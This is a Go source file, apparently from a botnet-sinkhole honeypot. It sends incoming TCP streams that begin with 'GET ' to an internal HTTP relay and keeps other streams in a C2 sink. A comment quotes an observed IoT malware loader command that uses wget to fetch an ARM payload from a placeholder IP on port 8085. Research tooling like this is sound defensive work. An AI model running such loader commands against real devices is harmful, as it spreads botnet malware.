package puits

// Chargeurs HTTP sur ports hauts (#4574, terrain gk6 09/12) : « wget http://<ip>:8085/pkgd.armv4l » est redirigé
// vers l'écouteur « autre » (seul 80 va au relais HTTP). Sans ce tri, la requête était gardée 20 s comme un flux C2,
// le chargeur échouait (« error getting response ») et la charge du catalogue n'était jamais remise. Un flux qui
// commence par « GET » est donc confié au gestionnaire HTTP (mêmes règles : GET sans corps seulement, relais vers
// le public, catalogue en repli) ; tout autre flux reste au puits C2, octets lus compris.

import (
	"bytes"
	"io"
	"net"
	"sync"
	"time"
)

// methodeGET : le seul début de flux remis au relais.
var methodeGET = []byte("GET ")

// triDelai : attente du premier octet avant de trancher (un bot C2 qui attend que le serveur parle d'abord).
const triDelai = 3 * time.Second

// connPrefixe : connexion dont les premiers octets ont déjà été lus pour le tri ; ils sont rendus en tête.
type connPrefixe struct {
	net.Conn
	r    io.Reader
	fini chan struct{}
	une  sync.Once
}

func (c *connPrefixe) Read(b []byte) (int, error) { return c.r.Read(b) }

func (c *connPrefixe) Close() error {
	c.une.Do(func() { close(c.fini) })
	return c.Conn.Close()
}

// ecouteurInterne : écouteur alimenté par servirAutreTCP, servi par un http.Server « http ».
type ecouteurInterne struct {
	ch    chan net.Conn
	ferme chan struct{}
	une   sync.Once
	addr  net.Addr
}

func nouvelEcouteurInterne(addr net.Addr) *ecouteurInterne {
	return &ecouteurInterne{ch: make(chan net.Conn), ferme: make(chan struct{}), addr: addr}
}

func (l *ecouteurInterne) Accept() (net.Conn, error) {
	select {
	case c := <-l.ch:
		return c, nil
	case <-l.ferme:
		return nil, net.ErrClosed
	}
}

func (l *ecouteurInterne) Close() error   { l.une.Do(func() { close(l.ferme) }); return nil }
func (l *ecouteurInterne) Addr() net.Addr { return l.addr }

// trier : lit le début du flux. Rend (flux à rejouer, vrai si c'est un GET HTTP).
func trier(c net.Conn) (io.Reader, bool) {
	tete := make([]byte, len(methodeGET))
	c.SetReadDeadline(time.Now().Add(triDelai))
	n, _ := io.ReadFull(c, tete)
	c.SetReadDeadline(time.Time{})
	tete = tete[:n]
	return io.MultiReader(bytes.NewReader(tete), c), bytes.Equal(tete, methodeGET)
}

// remettreHTTP : confie la connexion au serveur HTTP interne et attend qu'il l'ait fermée (accepter la ferme après).
func (p *Puits) remettreHTTP(c net.Conn, r io.Reader) bool {
	if p.httpHaut == nil {
		return false
	}
	cp := &connPrefixe{Conn: c, r: r, fini: make(chan struct{})}
	select {
	case p.httpHaut.ch <- cp:
	case <-p.httpHaut.ferme:
		return false
	case <-time.After(triDelai):
		return false
	}
	select {
	case <-cp.fini:
	case <-time.After(3 * time.Minute):
	}
	return true
}
